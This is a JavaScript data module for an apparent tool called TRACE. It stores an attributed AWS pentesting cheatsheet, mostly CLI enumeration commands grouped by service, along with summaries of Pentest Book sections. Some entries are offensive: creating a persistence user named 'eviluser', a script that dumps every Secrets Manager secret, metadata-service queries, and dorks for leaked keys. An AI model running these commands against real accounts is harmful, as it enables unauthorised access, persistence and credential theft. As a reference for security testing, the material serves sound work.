// Field cheatsheets attached to TRACE service nodes.
//
// RayRT's post is CC BY 4.0, so its commands are copied here with attribution
// and a list of the changes TRACE made. The Pentest Book repository publishes no
// license, so TRACE only links to its sections (pinned to a reviewed commit) and
// describes each one in its own words. Nothing from Pentest Book is copied.
export const cheatsheetReviewDate='30 November 2026';

export const rayrt={
  title:'AWS Pentesting Cheatsheet',
  author:'RayRT',
  posted:'21 July 2021',
  url:'https://rayrt.gitlab.io/posts/AWS-Pentest-Cheatsheet/',
  license:'CC BY 4.0',
  licenseUrl:'https://creativecommons.org/licenses/by/4.0/',
  changes:[
    'Commands are grouped under the TRACE service they query.',
    '"aws sts get-caller identity" corrected to "aws sts get-caller-identity".',
    '"--user-name &user" corrected to "--user-name $user".',
    'The missing local destination (".") added to "aws s3 cp".',
    '"scout –help" (en dash) corrected to "scout --help".',
  ],
};

export const pentestBookCommit='fef2fe741876d7bd6552f93ca10998fbfa7070c7';
export const pentestBook={
  title:'Pentest Book: Cloud / AWS',
  author:'six2dez',
  url:'https://www.pentest-book.com/enumeration/cloud/aws',
  reviewedSource:`https://github.com/six2dez/pentest-book/blob/${pentestBookCommit}/enumeration/cloud/aws.md`,
};

const cmd=(label,code)=>({label,code});
const group=(title,commands)=>({title,commands});

// Copied from RayRT (CC BY 4.0). Labels and commands keep the author's wording,
// except for the corrections listed in rayrt.changes.
export const rayrtServiceCommands={
  iam:[
    group('Identities and policies',[
      cmd('Enumerate users','aws iam list-users'),
      cmd('Enumerate Groups','aws iam list-groups'),
      cmd('Enumerate IAM roles','aws iam list-roles'),
      cmd('Enumerate IAM policies','aws iam list-policies'),
      cmd('Check MFA devices for users','aws iam list-virtual-mfa-devices'),
    ]),
    group('One user in depth',[
      cmd('Enumerate login profile','aws iam get-login-profile --user-name $user'),
      cmd('Enumerate Groups for that user','aws iam list-groups-for-user --user-name $user'),
      cmd('Enumerate policies attached to that user','aws iam list-attached-user-policies --user-name $user'),
      cmd('Enumerate certificates for that user','aws iam list-signing-certificates --user-name $user'),
      cmd('Enumerate SSH keys for that user','aws iam list-ssh-public-keys --user-name $user'),
      cmd('Get SSH Keys details','aws iam get-ssh-public-key --user-name $user --encoding PEM --ssh-public-key-id APKAUAWOPGE5M47NZEIT'),
    ]),
    group('Group, customer-managed, and role policies',[
      cmd('Enumerate group attached Policies','aws iam list-group-policies --group-name ad-admin\naws iam list-attached-group-policies --group-name ad-admin'),
      cmd('Searching for customer managed policies','aws iam list-policies --scope Local | grep -A2 PolicyName'),
      cmd('Check for policy details of ad-customer-managed-policy','aws iam get-policy --policy-arn arn:aws:iam::276384657722:policy/ad-customer-managed-policy'),
      cmd('Get the policy version document to check permissions that the policy grants','aws iam get-policy-version --policy-arn arn:aws:iam::276384657722:policy/ad-customer-managed-policy --version-id v1'),
      cmd('Enumerate details for roles','aws iam get-role --role-name ad-loggingrole'),
      cmd('Enumerate policies attached to roles','aws iam list-attached-role-policies --role-name ad-loggingrole\naws iam list-role-policies --role-name ad-loggingrole'),
    ]),
    group('Cross-account ("unauthenticated") principal check',[
      cmd('Apply to a bucket you own. If setting the policy succeeds, the target principal exists; if it fails, it does not.',`{
    "Version": "2012-10-17",
    "Statement": [
        {
            "Sid": "Example permissions",
            "Effect": "Deny",
            "Principal": {
                "AWS": "arn:aws:iam::TargetAccountID:role/role_name"
            },
            "Action": "s3:ListBucket",
            "Resource": "arn:aws:s3:::*bucket you own*"
        }
    ]
}`),
    ]),
    group('Persistence: new user with console password',[
      cmd('Create user','aws iam create-user --user-name eviluser'),
      cmd('Login profile (create-login-profile.json)',`{
  "UserName": "eviluser",
  "Password": "SuperSecretPassword",
  "PasswordResetRequired": false
}`),
      cmd('Attach the login profile to the new user','aws iam create-login-profile --cli-input-json file://create-login-profile.json'),
    ]),
    group('Pacu',[
      cmd('Install','mkdir pacu && cd pacu\npython3 -m venv venv && source venv/bin/activate\npip install -U pacu'),
      cmd('Import AWS keys for a specific profile','import_keys <profile name>'),
      cmd('Detect if keys are honey token keys','run iam__detect_honeytokens'),
      cmd('Enumerate account information and permissions','run iam__enum_users_roles_policies_groups\nrun iam__enum_permissions\nwhoami'),
      cmd('Check for privilege escalation','run iam__privesc_scan'),
    ]),
    group('Leaked keys (code-search dorks)',[
      cmd('Creds/Keys','filename:.bash_profile aws\nfilename:credentials aws_access_key_id\nfilename:credentials aws_secret_access_key'),
    ]),
    group('ScoutSuite findings listed for IAM',[
      cmd('Findings','Cross-Account AssumeRole Policy Lacks External ID and MFA\nLack of Key Rotation for (Active) Days\nUser without MFA'),
    ]),
  ],
  sts:[
    group('Caller identity',[
      cmd('Enumerate caller identity (whoami)','aws sts get-caller-identity'),
      cmd('You got keys? WhoAreYou?',`aws sts get-caller-identity --query "Arn" --output text | cut -d'/' -f2`),
    ]),
  ],
  s3:[
    group('Buckets and objects',[
      cmd('Enumerate all buckets','aws s3api list-buckets --query "Buckets[].Name"'),
      cmd('List S3 Buckets','aws s3api list-buckets'),
      cmd('Enumerate bucket objects','aws s3api list-objects-v2 --bucket data-extractor-repo\naws s3api list-objects --bucket file-uploader-saved-files'),
      cmd('Enumerate object versions','aws s3api list-object-versions --bucket data-extractor-repo'),
      cmd('Download objects from the S3 bucket','aws s3 cp s3://file-uploader-saved-files/flag .'),
      cmd('Create a bucket','aws s3api create-bucket --bucket my-bucket --region us-east-1'),
      cmd('Enumerate Bucket Location','aws s3api get-bucket-location --bucket data-extractor-repo'),
    ]),
    group('Public access, policies, and ACLs',[
      cmd('Check if S3 bucket is public','aws s3api get-public-access-block --bucket data-extractor-repo'),
      cmd('Enumerate bucket policy','aws s3api get-bucket-policy --bucket insecurecorp-code --output text | python -m json.tool'),
      cmd('Enumerate buckets ACLs and object ACLs','aws s3api get-bucket-acl --bucket file-uploader-saved-files\naws s3api get-object-acl --bucket file-uploader-saved-files --key flag'),
      cmd('Modify bucket policy','aws s3api put-bucket-policy --bucket $bucketName --policy file://policy.json'),
      cmd('Modify bucket ACL','aws s3api put-bucket-acl --bucket $bucketName --access-control-policy file://acl.json'),
    ]),
    group('Search-engine dorks',[
      cmd('S3','site:http://s3.amazonaws.com intitle:index.of.bucket\nsite:http://amazonaws.com inurl:".s3.amazonaws.com/"\nsite:.s3.amazonaws.com "Company"\nintitle:index.of.bucket\nsite:http://s3.amazonaws.com intitle:Bucket loading\nsite:*.amazonaws.com inurl:index.html\nsite:s3.amazonaws.com filetype:sql\nsite:s3.amazonaws.com filetype:json\nsite:s3.amazonaws.com intext:"AccessKeyId"\nsite:s3.amazonaws.com ext:log'),
    ]),
    group('ScoutSuite findings listed for S3',[
      cmd('Findings','All Actions Authorized to All Principals\nBucket Public Access Via Policy'),
    ]),
  ],
  ec2:[
    group('Instances',[
      cmd('Enumerate information about all instances','aws ec2 describe-instances'),
      cmd('Enumerate information about a specific region','aws ec2 describe-instances --region $region'),
      cmd('Enumerate information about specific instance','aws ec2 describe-instances --instance-ids $ID'),
      cmd('Decode instance user data','aws ec2 describe-instance-attribute --attribute userData --region $region --instance-id $instanceId --query UserData.Value --output text > encodeddata; base64 --decode encodeddata'),
      cmd('Instance Metadata Service URL','curl http://169.254.169.254/latest/meta-data'),
    ]),
    group('ScoutSuite findings listed for EC2',[
      cmd('Findings','EBS Snapshot Not Encrypted\nPotential Secret in Instance User Data'),
    ]),
  ],
  vpc:[
    group('Network inventory',[
      cmd('Enumerate VPCs','aws ec2 describe-vpcs'),
      cmd('Enumerate EC2 subnets','aws ec2 describe-subnets'),
      cmd('Enumerate EC2 network interfaces','aws ec2 describe-network-interfaces'),
      cmd('List DirectConnect (VPN) connections','aws directconnect describe-connections'),
    ]),
  ],
  lambda:[
    group('Layers',[
      cmd('Enumerate lambda layers','aws lambda list-layers'),
      cmd('Enumerate lambda layers versions and compatible runtimes','aws lambda list-layer-versions --layer-name php-runtime'),
      cmd('Enumerate lambda layer version information','aws lambda get-layer-version --layer-name php-runtime --version-number 2'),
    ]),
    group('Functions and events',[
      cmd('Enumerate lambda functions','aws lambda list-functions'),
      cmd('Enumerate lambda function details','aws lambda get-function --function-name $functionName'),
      cmd('Enumerate events','aws lambda list-event-source-mappings --function-name $functionName'),
    ]),
  ],
  dynamodb:[
    group('Tables and items',[
      cmd('Enumerate tables associated with the current account','aws dynamodb list-tables'),
      cmd('Enumerate information about the table','aws dynamodb describe-table --table-name $tableName'),
      cmd('Enumerate items and attributes in a table','aws dynamodb scan --table-name $tableName'),
      cmd('Enumerate backup of a table','aws dynamodb describe-backup --backup-arn $backupArn'),
      cmd('Add new table to your account','aws dynamodb create-table --attribute-definitions --table-name --key-schema'),
      cmd('Edit an item attribute or adds new item to the table','aws dynamodb update-item --table-name --key'),
    ]),
  ],
  rds:[
    group('Instances and leaked credentials',[
      cmd('List AWS RDS (SQL)','aws rds describe-db-instances --region $regionName'),
      cmd('Creds/Keys dork','rds.amazonaws.com password'),
    ]),
  ],
  secretsmanager:[
    group('Secrets',[
      cmd('List all secrets, sorts by Name',`aws secretsmanager list-secrets --query 'sort_by(SecretList, &Name)[]'`),
      cmd('Get specific secret, as jq','aws secretsmanager get-secret-value --secret-id $SECRET_ID | jq -r ".SecretString"'),
      cmd('Python3 script, get all secrets',`#!/usr/bin/env python3

import json
import subprocess

secrets = json.loads(subprocess.getoutput("aws secretsmanager list-secrets"))
for secret in secrets.values():
    for s in secret:
        name = s.get('Name')
        data = json.loads(subprocess.getoutput("aws secretsmanager get-secret-value --secret-id {}".format(name)))
        value = data.get('SecretString')
        print("{}: {}".format(name, value))`),
    ]),
  ],
};

// RayRT commands with no direct TRACE node. They stay on the Sources page
// instead of being attached to a neighbouring service.
export const rayrtAccountWide=[
  group('Setup',[
    cmd('Set AWS programmatic keys for authentication (use --profile= for a new profile)','aws configure'),
  ]),
  group('CodeDeploy',[
    cmd('Enumerate WebApps','aws deploy list-applications'),
  ]),
  group('ScoutSuite',[
    cmd('Installation','virtualenv -p python3 venv\nsource venv/bin/activate\npip install scoutsuite\nscout --help'),
    cmd('Run','scout aws --profile myprofile'),
  ]),
];

const section=(anchor,heading,focus)=>({
  anchor,heading,focus,
  url:`${pentestBook.url}#${anchor}`,
  reviewedSource:`${pentestBook.reviewedSource}#${anchor}`,
});

// Headings verified in enumeration/cloud/aws.md at pentestBookCommit.
// Focus lines are TRACE summaries, not quotations.
export const pentestBookAnchors=['instance-metadata-service-imds','ssrf-bypass-techniques','aws-basic-info','s3','iam','ebs','ec2','cloudfront','aws-lambda','aws-rds','ecr','ecs','aws-cognito-api','aws-systems-manager'];

export const pentestBookSections={
  iam:[section('iam','IAM','Credential profiles, key-ID prefixes, policy enumeration loops, and IAM enumeration and privilege-escalation tools.')],
  sts:[section('iam','IAM (STS calls)','The IAM section also covers caller identity, account lookup from an access key, session tokens, and the ASIA prefix for temporary keys.')],
  ec2:[
    section('instance-metadata-service-imds','Instance Metadata Service (IMDS)','IMDSv1 and IMDSv2 request flow, the instance-role credential path, and how to check which version an instance enforces.'),
    section('ec2','EC2','Instance, snapshot, and security-group enumeration, plus user-data and AMI abuse examples.'),
    section('ebs','EBS','Locating public snapshots and mounting one from a volume to inspect its contents.'),
  ],
  ecs:[
    section('ssrf-bypass-techniques','SSRF Bypass Techniques','Includes the ECS/Fargate container-credentials endpoint alongside encoded metadata addresses.'),
    section('ecs','ECS','Short service description only.'),
  ],
  fargate:[section('ssrf-bypass-techniques','SSRF Bypass Techniques','The container-credentials endpoint listed for ECS also applies to Fargate tasks.')],
  eks:[section('aws-basic-info','AWS basic info','Contains a cluster listing, kubeconfig update, and Kubernetes secret read sequence.')],
  s3:[section('s3','S3','Bucket discovery tools, permission checks, takeover of deleted bucket names, and writable-bucket script injection.')],
  rds:[section('aws-rds','AWS RDS','Restoring a public snapshot into an attacker-controlled instance and resetting its master password.')],
  lambda:[section('aws-lambda','AWS Lambda','Function code download, command injection through API endpoints, and credential reads from process environment.')],
  cloudfront:[section('cloudfront','Cloudfront','Alternate-domain (CNAME) hijacking when a pointed hostname is missing from the distribution.')],
  ecr:[section('ecr','ECR','Registry login, image listing, and layer download.')],
  cognito:[section('aws-cognito-api','AWS Cognito API','Watching for GetCredentialsForIdentity calls that hand out temporary AWS credentials.')],
  systemsmanager:[section('aws-systems-manager','AWS Systems Manager','Run Command execution, remote-script shells, and Parameter Store reads.')],
};

export const cheatsheetsForService=id=>({
  commands:rayrtServiceCommands[id]||[],
  sections:pentestBookSections[id]||[],
});
export const cheatsheetCommandCount=groups=>groups.reduce((total,item)=>total+item.commands.length,0);
export const cheatsheetSearchText=id=>{
  const {commands,sections}=cheatsheetsForService(id);
  return [...commands.flatMap(item=>[item.title,...item.commands.flatMap(entry=>[entry.label,entry.code])]),...sections.flatMap(item=>[item.heading,item.focus])].join(' ');
};
